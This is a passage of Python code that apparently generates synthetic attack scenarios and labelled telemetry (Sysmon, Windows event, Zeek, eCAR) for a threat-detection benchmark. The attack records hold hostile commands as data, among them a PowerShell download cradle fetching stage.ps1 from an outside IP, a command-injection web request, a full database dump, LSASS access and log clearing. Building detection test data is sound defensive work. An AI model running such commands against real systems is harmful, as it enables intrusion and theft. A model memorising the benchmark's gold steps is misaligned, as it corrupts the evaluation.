            actor_id=_det_uuid("svc-ctrl"),
            pid=7712,
            ppid=640,
            user="NT AUTHORITY\\SYSTEM",
            image=proc_img,
            parent_image="C:\\Windows\\System32\\services.exe",
            cmd=f'"{proc_img}" --daemon',
            logon_id="0x3e7",
        ),
        step="S1",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="s1-sysmon-create",
        rel_fp=sysmon_fp,
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=t0,
            computer=host,
            record_id=940001,
            fields={
                "ProcessGuid": "{" + proc_oid + "}",
                "ProcessId": "7712",
                "Image": proc_img,
                "CommandLine": f'"{proc_img}" --daemon',
                "ParentImage": "C:\\Windows\\System32\\services.exe",
                "User": "NT AUTHORITY\\SYSTEM",
            },
        ),
        step="S1",
        tactics=["TA0002"],
    )

    for i in range(65):
        dll_name = f"corp_syslib_{i:02d}.dll"
        b.inject_benign_xml(
            tag=f"ambient-dll-{i}",
            rel_fp=sysmon_fp,
            xml_block=_make_sysmon_xml(
                event_id=7,
                ts=t0 + 2.0 + i * 0.4,
                computer=host,
                record_id=940100 + i,
                fields={
                    "ProcessGuid": "{" + proc_oid + "}",
                    "ProcessId": "7712",
                    "Image": proc_img,
                    "ImageLoaded": f"C:\\Windows\\System32\\{dll_name}",
                    "Signed": "true",
                    "SignatureStatus": "Valid",
                },
            ),
        )

    for i in range(35):
        ft = t0 + 35.0 + i * 2.5
        b.inject_benign_line(
            tag=f"ambient-flow-{i}",
            rel_fp=ecar_fp,
            line=_ecar_generic(
                ts=ft,
                host="WKS-ENG-021",
                obj="FLOW",
                action="CONNECT",
                oid=_det_uuid(f"ambient-flow:{i}"),
                actor_id=proc_oid,
                pid=7712,
                ppid=640,
                user="NT AUTHORITY\\SYSTEM",
                props={
                    "image_path": proc_img,
                    "src_ip": "10.20.20.21",
                    "src_port": str(54000 + i),
                    "dst_ip": "10.20.50.10",
                    "dst_port": "443",
                    "direction": "OUTBOUND",
                },
            ),
        )

    b.inject_xml(
        tag="s2-sideload-dll",
        rel_fp=sysmon_fp,
        xml_block=_make_sysmon_xml(
            event_id=7,
            ts=t0 + 150.0,
            computer=host,
            record_id=940500,
            fields={
                "ProcessGuid": "{" + proc_oid + "}",
                "ProcessId": "7712",
                "Image": proc_img,
                "ImageLoaded": "C:\\Users\\Public\\corpsync_ext.dll",
                "Signed": "false",
                "SignatureStatus": "Unsigned",
            },
        ),
        step="S2",
        tactics=["TA0005"],
    )
    c2_uid = "CnoisyHijackC2"
    c2_cert = "FnoisyHijackCert"
    b.inject_line(
        tag="s3-c2-flow",
        rel_fp=ecar_fp,
        line=_ecar_generic(
            ts=t0 + 170.0,
            host="WKS-ENG-021",
            obj="FLOW",
            action="CONNECT",
            oid=_det_uuid("noisy-c2-flow"),
            actor_id=proc_oid,
            pid=7712,
            ppid=640,
            user="NT AUTHORITY\\SYSTEM",
            props={
                "image_path": proc_img,
                "src_ip": "10.20.20.21",
                "src_port": "59110",
                "dst_ip": "203.0.113.77",
                "dst_port": "443",
                "direction": "OUTBOUND",
            },
        ),
        step="S3",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="s3-zeek-conn",
        rel_fp=sensor_conn,
        line=_zeek_conn(t0 + 170.1, c2_uid, "10.20.20.21", 59110, "203.0.113.77", 443),
        step="S3",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="s3-zeek-ssl",
        rel_fp=sensor_ssl,
        line=_zeek_ssl(t0 + 170.2, c2_uid, "10.20.20.21", 59110, "203.0.113.77", 443, cert_fuid=c2_cert),
        step="S3",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="s3-zeek-x509",
        rel_fp=sensor_x509,
        line=_zeek_x509(t0 + 170.3, c2_cert, "CN=203.0.113.77", "CN=203.0.113.77"),
        step="S3",
        tactics=["TA0011"],
    )
    b.inject_xml(
        tag="s4-lsass-open",
        rel_fp=sysmon_fp,
        xml_block=_make_sysmon_xml(
            event_id=10,
            ts=t0 + 210.0,
            computer=host,
            record_id=940550,
            fields={
                "SourceProcessGuid": "{" + proc_oid + "}",
                "SourceProcessId": "7712",
                "SourceImage": proc_img,
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "GrantedAccess": "0x1010",
            },
        ),
        step="S4",
        tactics=["TA0006"],
    )
    return b.finalize()


def _build_multi_cluster_bystander() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "apt29-adfs", HARD_B_DIR / "hb-multi-cluster-bystander")
    b.prepare_clean_background()
    t0 = 1704085000.0
    host = "WKS-ENG-021.example.local"
    ecar_fp = f"data/{host}/ecar.json"
    sysmon_fp = f"data/{host}/windows_event_sysmon.xml"
    winsec_fp = f"data/{host}/windows_event_security.xml"

    for i in range(8):
        ts = t0 - 120.0 + i * 45.0
        b_oid = _det_uuid(f"bystander-job:{i}")
        b.inject_benign_line(
            tag=f"bystander-proc-{i}",
            rel_fp=ecar_fp,
            line=_ecar_proc_create(
                ts=ts,
                host="WKS-ENG-021",
                oid=b_oid,
                actor_id=_det_uuid("taskeng"),
                pid=8100 + i,
                ppid=900,
                user="EXAMPLE\\build_svc",
                image="C:\\Program Files\\Git\\usr\\bin\\git.exe",
                parent_image="C:\\Windows\\System32\\cmd.exe",
                cmd="git.exe fetch --quiet origin main",
                logon_id="0x61c00",
            ),
        )

    p_atk = _det_uuid("bystander-atk-ps")
    cmd_atk = "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.62/stage.ps1')\""
    b.inject_line(
        tag="s1-ps-cradle",
        rel_fp=ecar_fp,
        line=_ecar_proc_create(
            ts=t0 + 20.0,
            host="WKS-ENG-021",
            oid=p_atk,
            actor_id=_det_uuid("word-macro"),
            pid=9810,
            ppid=3420,
            user="EXAMPLE\\e.zhao",
            image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            parent_image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            cmd=cmd_atk,
            logon_id="0x77e20",
        ),
        step="S1",
        tactics=["TA0001", "TA0002"],
    )
    b.inject_xml(
        tag="s1-sysmon-ps",
        rel_fp=sysmon_fp,
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=t0 + 20.0,
            computer=host,
            record_id=950001,
            fields={
                "ProcessGuid": "{" + p_atk + "}",
                "ProcessId": "9810",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": cmd_atk,
                "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                "User": "EXAMPLE\\e.zhao",
            },
        ),
        step="S1",
        tactics=["TA0001", "TA0002"],
    )
    for j in range(25):
        b.inject_benign_xml(
            tag=f"bystander-sys32-dll-{j}",
            rel_fp=sysmon_fp,
            xml_block=_make_sysmon_xml(
                event_id=7,
                ts=t0 + 20.5 + j * 0.2,
                computer=host,
                record_id=950100 + j,
                fields={
                    "ProcessGuid": "{" + p_atk + "}",
                    "ProcessId": "9810",
                    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "ImageLoaded": f"C:\\Windows\\System32\\ps_runtime_{j:02d}.dll",
                },
            ),
        )
    b.inject_xml(
        tag="s2-schtask-4698",
        rel_fp=winsec_fp,
        xml_block=_make_winsec_xml(
            event_id=4698,
            ts=t0 + 55.0,
            computer=host,
            record_id=950200,
            fields={
                "SubjectUserName": "e.zhao",
                "TaskName": "\\CorpSyncRefresh",
                "TaskContent": "<Task><Actions><Exec><Command>C:\\Users\\Public\\sync_runner.exe</Command></Exec></Actions></Task>",
            },
        ),
        step="S2",
        tactics=["TA0003"],
    )
    p_drop = _det_uuid("bystander-drop")
    b.inject_line(
        tag="s3-runner-exec",
        rel_fp=ecar_fp,
        line=_ecar_proc_create(
            ts=t0 + 90.0,
            host="WKS-ENG-021",
            oid=p_drop,
            actor_id=p_atk,
            pid=9880,
            ppid=9810,
            user="EXAMPLE\\e.zhao",
            image="C:\\Users\\Public\\sync_runner.exe",
            parent_image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            cmd="C:\\Users\\Public\\sync_runner.exe --beacon 198.51.100.62",
            logon_id="0x77e20",
        ),
        step="S3",
        tactics=["TA0002", "TA0011"],
    )
    b.inject_line(
        tag="s3-c2-flow",
        rel_fp=ecar_fp,
        line=_ecar_generic(
            ts=t0 + 95.0,
            host="WKS-ENG-021",
            obj="FLOW",
            action="CONNECT",
            oid=_det_uuid("bystander-flow"),
            actor_id=p_drop,
            pid=9880,
            ppid=9810,
            user="EXAMPLE\\e.zhao",
            props={
                "image_path": "C:\\Users\\Public\\sync_runner.exe",
                "src_ip": "10.20.20.21",
                "src_port": "58421",
                "dst_ip": "198.51.100.62",
                "dst_port": "443",
                "direction": "OUTBOUND",
            },
        ),
        step="S3",
        tactics=["TA0011"],
    )
    return b.finalize()


def _build_slow_lateral_3hop() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "uat4356", HARD_B_DIR / "hb-slow-lateral-3hop")
    b.prepare_clean_background()
    t0 = 1704010000.0
    sensor_smtp = "data/SENSOR-NET-01/smtp.json"
    sensor_files = "data/SENSOR-NET-01/files.json"
    wks = "WKS-FIN-014.example.local"
    db = "DB-01.example.local"
    dc = "DC-01.example.local"

    uid_phish = "CslowPhish01"
    fuid_phish = "FslowPhish01"
    b.inject_line(
        tag="s1-smtp",
        rel_fp=sensor_smtp,
        line=_zeek_smtp(
            t0,
            uid_phish,
            "198.51.100.15",
            "10.20.40.10",
            "billing@ext-partner-pay.biz",
            "l.wang@example.local",
            "Urgent Wire Verification",
            fuid_phish,
        ),
        step="S1",
        tactics=["TA0001"],
    )
    b.inject_line(
        tag="s1-smtp-file",
        rel_fp=sensor_files,
        line=_zeek_file(
            t0 + 1.0,
            fuid_phish,
            uid_phish,
            "198.51.100.15",
            "10.20.40.10",
            "SMTP",
            "Wire_Verify.hta",
            "application/hta",
        ),
        step="S1",
        tactics=["TA0001"],
    )

    t1 = t0 + 2400.0
    p_wks = _det_uuid("slow-wks-mshta")
    b.inject_line(
        tag="s2-wks-exec",
        rel_fp=f"data/{wks}/ecar.json",
        line=_ecar_proc_create(
            ts=t1,
            host="WKS-FIN-014",
            oid=p_wks,
            actor_id=_det_uuid("outlook-wks"),
            pid=6610,
            ppid=2890,
            user="EXAMPLE\\l.wang",
            image="C:\\Windows\\System32\\mshta.exe",
            parent_image="C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
            cmd="mshta.exe C:\\Users\\l.wang\\Downloads\\Wire_Verify.hta",
            logon_id="0x3310a",
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )

    t2 = t1 + 5700.0
    b.inject_line(
        tag="s3-wks-to-db-flow",
        rel_fp=f"data/{wks}/ecar.json",
        line=_ecar_generic(
            ts=t2,
            host="WKS-FIN-014",
            obj="FLOW",
            action="CONNECT",
            oid=_det_uuid("slow-flow-db"),
            actor_id=p_wks,
            pid=6610,
            ppid=2890,
            user="EXAMPLE\\l.wang",
            props={
                "image_path": "C:\\Windows\\System32\\mshta.exe",
                "src_ip": "10.20.20.14",
                "src_port": "51990",
                "dst_ip": "10.20.40.10",
                "dst_port": "5985",
                "direction": "OUTBOUND",
            },
        ),
        step="S3",
        tactics=["TA0008"],
    )
    b.inject_xml(
        tag="s3-db-4624",
        rel_fp=f"data/{db}/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4624,
            ts=t2 + 1.0,
            computer=db,
            record_id=960101,
            fields={
                "TargetUserName": "l.wang",
                "TargetLogonId": "0x91db2",
                "LogonType": "3",
                "IpAddress": "10.20.20.14",
                "WorkstationName": "WKS-FIN-014",
            },
        ),
        step="S3",
        tactics=["TA0008"],
    )
    p_db = _det_uuid("slow-db-dump")
    b.inject_line(
        tag="s3-db-mysqldump",
        rel_fp=f"data/{db}/ecar.json",
        line=_ecar_proc_create(
            ts=t2 + 15.0,
            host="DB-01",
            oid=p_db,
            actor_id=_det_uuid("db-wsmprov"),
            pid=7140,
            ppid=1600,
            user="EXAMPLE\\l.wang",
            image="C:\\Program Files\\MySQL\\bin\\mysqldump.exe",
            parent_image="C:\\Windows\\System32\\wsmprovhost.exe",
            cmd="mysqldump.exe --all-databases > C:\\Users\\Public\\db_all.sql",
            logon_id="0x91db2",
        ),
        step="S3",
        tactics=["TA0009", "TA0002"],
    )

    t3 = t2 + 1500.0
    b.inject_xml(
        tag="s4-dc-4662",
        rel_fp=f"data/{dc}/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4662,
            ts=t3,
            computer=dc,
            record_id=960201,
            fields={
                "SubjectUserName": "l.wang",
                "SubjectLogonId": "0x91db2",
                "ObjectType": "domainDNS",
                "Properties": "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}",
                "AccessMask": "0x100",
            },
        ),
        step="S4",
        tactics=["TA0006"],
    )
    return b.finalize()


def _build_persist_service_wmi_smb() -> dict[str, Any]:
    b = HardBBuilder(TRAIN_DIR / "2024-05-30-apt28", HARD_B_DIR / "hb-persist-service-wmi-smb")
    b.prepare_clean_background()
    t0 = 1717090000.0
    wks = "WKS-HR-009.example.local"
    dc = "DC-01.example.local"
    sensor_smtp = "data/SENSOR-NET-01/smtp.json"
    sensor_files = "data/SENSOR-NET-01/files.json"
    sensor_smb = "data/SENSOR-NET-01/smb_files.json"

    uid_s = "CbridgeSmtp01"
    fuid_s = "FbridgeSmtp01"
    b.inject_line(
        tag="s1-smtp",
        rel_fp=sensor_smtp,
        line=_zeek_smtp(
            t0,
            uid_s,
            "203.0.113.52",
            "10.20.40.10",
            "hr-notice@external-recruiter.org",
            "k.liu@example.local",
            "Resume Package",
            fuid_s,
        ),
        step="S1",
        tactics=["TA0001"],
    )
    b.inject_line(
        tag="s1-smtp-file",
        rel_fp=sensor_files,
        line=_zeek_file(
            t0 + 0.5,
            fuid_s,
            uid_s,
            "203.0.113.52",
            "10.20.40.10",
            "SMTP",
            "Candidate_CV.lnk",
            "application/x-ms-shortcut",
        ),
        step="S1",
        tactics=["TA0001"],
    )

    p_drop = _det_uuid("bridge-wks-proc")
    b.inject_line(
        tag="s2-wks-proc",
        rel_fp=f"data/{wks}/ecar.json",
        line=_ecar_proc_create(
            ts=t0 + 45.0,
            host="WKS-HR-009",
            oid=p_drop,
            actor_id=_det_uuid("wks-expl-hr"),
            pid=5120,
            ppid=1920,
            user="EXAMPLE\\k.liu",
            image="C:\\Users\\k.liu\\AppData\\Local\\Temp\\cv_loader.exe",
            parent_image="C:\\Windows\\explorer.exe",
            cmd="C:\\Users\\k.liu\\AppData\\Local\\Temp\\cv_loader.exe -install",
            logon_id="0x44f10",
        ),
        step="S2",
        tactics=["TA0002"],
    )

    b.inject_xml(
        tag="s3-svc-7045",
        rel_fp=f"data/{wks}/System.xml",
        xml_block=_make_channel_xml(
            provider="Service Control Manager",
            channel="System",
            event_id=7045,
            ts=t0 + 60.0,
            computer=wks,
            record_id=970001,
            exec_pid=5120,
            fields={
                "ServiceName": "CorpPrintSync",
                "ImagePath": "C:\\Users\\k.liu\\AppData\\Local\\Temp\\cv_loader.exe --svc",
                "ServiceType": "user mode service",
                "StartType": "auto start",
            },
        ),
        step="S3",
        tactics=["TA0003"],
    )
    b.inject_xml(
        tag="s3-reg-13",
        rel_fp=f"data/{wks}/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=13,
            ts=t0 + 64.0,
            computer=wks,
            record_id=970002,
            fields={
                "ProcessGuid": "{" + p_drop + "}",
                "ProcessId": "5120",
                "Image": "C:\\Users\\k.liu\\AppData\\Local\\Temp\\cv_loader.exe",
                "TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\CorpPrintSync",
                "Details": "C:\\Users\\k.liu\\AppData\\Local\\Temp\\cv_loader.exe",
            },
        ),
        step="S3",
        tactics=["TA0003"],
    )
    b.inject_xml(
        tag="s3-wmi-20",
        rel_fp=f"data/{wks}/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=20,
            ts=t0 + 68.0,
            computer=wks,
            record_id=970003,
            fields={
                "ProcessGuid": "{" + p_drop + "}",
                "ProcessId": "5120",
                "Name": "SyncConsumer",
                "Destination": "C:\\Users\\k.liu\\AppData\\Local\\Temp\\cv_loader.exe",
            },
        ),
        step="S3",
        tactics=["TA0003"],
    )

    b.inject_line(
        tag="s4-smb-copy",
        rel_fp=sensor_smb,
        line=json.dumps(
            {
                "ts": t0 + 130.0,
                "uid": "CbridgeSmb01",
                "id.orig_h": "10.20.20.9",
                "id.orig_p": 52411,
                "id.resp_h": "10.20.10.10",
                "id.resp_p": 445,
                "action": "SMB::FILE_WRITE",
                "path": "\\\\10.20.10.10\\ADMIN$",
                "name": "svc_helper.exe",
            },
            ensure_ascii=False,
        ),
        step="S4",
        tactics=["TA0008"],
    )
    b.inject_xml(
        tag="s4-dc-5145",
        rel_fp=f"data/{dc}/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=5145,
            ts=t0 + 131.0,
            computer=dc,
            record_id=970101,
            fields={
                "SubjectUserName": "k.liu",
                "IpAddress": "10.20.20.9",
                "ShareName": "\\\\*\\ADMIN$",
                "RelativeTargetName": "svc_helper.exe",
            },
        ),
        step="S4",
        tactics=["TA0008"],
    )
    b.inject_xml(
        tag="s5-dc-4728",
        rel_fp=f"data/{dc}/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4728,
            ts=t0 + 170.0,
            computer=dc,
            record_id=970201,
            fields={
                "SubjectUserName": "k.liu",
                "TargetUserName": "Domain Admins",
                "MemberName": "CN=k.liu,CN=Users,DC=example,DC=local",
            },
        ),
        step="S5",
        tactics=["TA0004", "TA0003"],
    )
    b.inject_xml(
        tag="s5-dc-1102",
        rel_fp=f"data/{dc}/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=1102,
            ts=t0 + 190.0,
            computer=dc,
            record_id=970202,
            fields={
                "SubjectUserName": "k.liu",
                "SubjectDomainName": "EXAMPLE",
            },
        ),
        step="S5",
        tactics=["TA0112"],
    )
    return b.finalize()


def _build_shared_c2_pair(variant: str) -> dict[str, Any]:
    is_a = variant == "a"
    scen_name = f"hb-shared-c2-pattern-{variant}"
    src_train = TRAIN_DIR / ("apt29-adfs" if is_a else "uat4356")
    b = HardBBuilder(src_train, HARD_B_DIR / scen_name)
    b.prepare_clean_background()

    t0 = 1704095000.0 if is_a else 1704045000.0
    ext_ip = "198.51.100.71" if is_a else "203.0.113.194"
    victim_host = "WEB-01" if is_a else "APP-LNX-02"
    victim_fqdn = f"{victim_host}.example.local"
    victim_ip = "10.20.30.12" if is_a else "10.20.40.20"
    web_fp = f"data/{victim_fqdn}/web_access.log"
    ecar_fp = f"data/{victim_fqdn}/ecar.json"
    sensor_conn = "data/SENSOR-NET-01/conn.json"
    sensor_ssl = "data/SENSOR-NET-01/ssl.json"
    sensor_x509 = "data/SENSOR-NET-01/x509.json"

    b.inject_line(
        tag="s1-web-exploit",
        rel_fp=web_fp,
        line=f'{ext_ip} - - [{_clf_from_ts(t0)}] "GET /api/v2/health.php?cmd=id;uname+-a HTTP/1.1" 200 1842 "-" "curl/7.88.1"',
        step="S1",
        tactics=["TA0001"],
    )
    p_sh = _det_uuid(f"shared-c2-sh:{variant}")
    b.inject_line(
        tag="s2-web-shell",
        rel_fp=ecar_fp,
        line=_ecar_proc_create(
            ts=t0 + 2.0,
            host=victim_host,
            oid=p_sh,
            actor_id=_det_uuid(f"nginx-worker:{variant}"),
            pid=9120 if is_a else 9320,
            ppid=1220,
            user="www-data",
            image="/bin/sh",
            parent_image="/usr/sbin/nginx",
            cmd="/bin/sh -c id; uname -a; /var/tmp/.worker_sync",
        ),
        step="S2",
        tactics=["TA0002", "TA0007"],
    )
    p_c2 = _det_uuid(f"shared-c2-bin:{variant}")
    b.inject_line(
        tag="s3-c2-bin",
        rel_fp=ecar_fp,
        line=_ecar_proc_create(
            ts=t0 + 10.0,
            host=victim_host,
            oid=p_c2,
            actor_id=p_sh,
            pid=9155 if is_a else 9355,
            ppid=9120 if is_a else 9320,
            user="www-data",
            image="/var/tmp/.worker_sync",
            parent_image="/bin/sh",
            cmd=f"/var/tmp/.worker_sync --peer {ext_ip}:443",
        ),
        step="S3",
        tactics=["TA0002", "TA0005"],
    )
    zuid = f"CsharedC2{variant.upper()}01"
    cfuid = f"FsharedCert{variant.upper()}01"
    b.inject_line(
        tag="s4-c2-flow",
        rel_fp=ecar_fp,
        line=_ecar_generic(
            ts=t0 + 12.0,
            host=victim_host,
            obj="FLOW",
            action="CONNECT",
            oid=_det_uuid(f"shared-c2-flow:{variant}"),
            actor_id=p_c2,
            pid=9155 if is_a else 9355,
            ppid=9120 if is_a else 9320,
            user="www-data",
            props={
                "image_path": "/var/tmp/.worker_sync",
                "src_ip": victim_ip,
                "src_port": "49210",
                "dst_ip": ext_ip,
                "dst_port": "443",
                "direction": "OUTBOUND",
            },
        ),
        step="S4",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="s4-zeek-conn",
        rel_fp=sensor_conn,
        line=_zeek_conn(t0 + 12.1, zuid, victim_ip, 49210, ext_ip, 443, orig_bytes=840, resp_bytes=1620),
        step="S4",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="s4-zeek-ssl",
        rel_fp=sensor_ssl,
        line=_zeek_ssl(t0 + 12.2, zuid, victim_ip, 49210, ext_ip, 443, cert_fuid=cfuid),
        step="S4",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="s4-zeek-x509",
        rel_fp=sensor_x509,
        line=_zeek_x509(t0 + 12.3, cfuid, f"CN={ext_ip}", f"CN={ext_ip}"),
        step="S4",
        tactics=["TA0011"],
    )
    return b.finalize()


def build_all() -> list[dict[str, Any]]:
    HARD_B_DIR.mkdir(parents=True, exist_ok=True)
    builders = [
        _build_benign_admin_ps_winrm,
        _build_benign_vendor_mail_diag,
        _build_benign_vuln_scan_patch,
        _build_stealth_linux_lotl,
        _build_stealth_win_lotl,
        _build_stealth_nonstd_channel,
        _build_noisy_host_process_hijack,
        _build_multi_cluster_bystander,
        _build_slow_lateral_3hop,
        _build_persist_service_wmi_smb,
        lambda: _build_shared_c2_pair("a"),
        lambda: _build_shared_c2_pair("b"),
    ]
    summaries: list[dict[str, Any]] = []
    for fn in builders:
        info = fn()
        summaries.append(info)
        print(
            f"[OK] {info['scenario']:<34} records={info['total_records']:>7} "
            f"gold={info['gold_ids']:>2} steps={info['steps']} tas={info['tactics']}"
        )
    return summaries


if __name__ == "__main__":
    build_all()
